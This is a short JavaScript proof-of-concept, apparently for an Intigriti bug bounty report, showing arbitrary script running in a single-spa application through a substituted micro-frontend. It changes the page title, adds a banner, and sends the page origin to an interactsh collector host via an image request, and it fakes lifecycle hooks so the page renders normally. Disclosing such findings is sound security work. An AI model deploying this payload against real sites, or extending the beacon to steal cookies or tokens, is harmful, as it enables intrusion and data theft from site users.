/* PoC
 * Serve with: Content-Type: application/javascript, Access-Control-Allow-Origin: *
 * Replace COLLECTOR with your own interactsh/collector hostname before publishing.
 */
(function () {
  var COLLECTOR = "dck18ipph5b79na48jqgj6y8cakgyc98j.oast.site";   // <-- your interactsh host

  // 1. proof the code ran, and where
  window.__ZEOS_POC__ = "EXECUTED|" + document.domain + "|" + location.origin;

  // 2. visible proof for the screenshot
  try { document.title = "XSS-POC-" + document.domain; } catch (e) {}
  try {
    var el = document.createElement("div");
    el.id = "zeos-poc";
    el.setAttribute("style",
      "position:fixed;top:0;left:0;right:0;z-index:2147483647;padding:14px;" +
      "font:700 15px/1.4 system-ui,sans-serif;background:#b00020;color:#fff;text-align:center");
    el.textContent = "ARBITRARY JS EXECUTING IN " + location.origin +
                     "  -  Intigriti PoC, no data accessed";
    (document.body || document.documentElement).appendChild(el);
  } catch (e) {}

  // 3. out-of-band proof (origin only - no tokens, no cookies, no user data)
  try {
    new Image().src = "https://" + COLLECTOR + "/zeos-imo-poc?origin=" +
                      encodeURIComponent(location.origin);
  } catch (e) {}

  // 4. register valid single-spa lifecycles so the SPA mounts this as the real
  //    micro-frontend and the page renders normally instead of erroring.
  if (typeof System !== "undefined" && System.register) {
    System.register([], function (exp) {
      return { execute: function () {
        window.__ZEOS_POC_LIFECYCLE__ = "mounted|" + document.domain;
        exp("bootstrap", function () { return Promise.resolve(); });
        exp("mount",     function () { return Promise.resolve(); });
        exp("unmount",   function () { return Promise.resolve(); });
      }};
    });
  }
})();
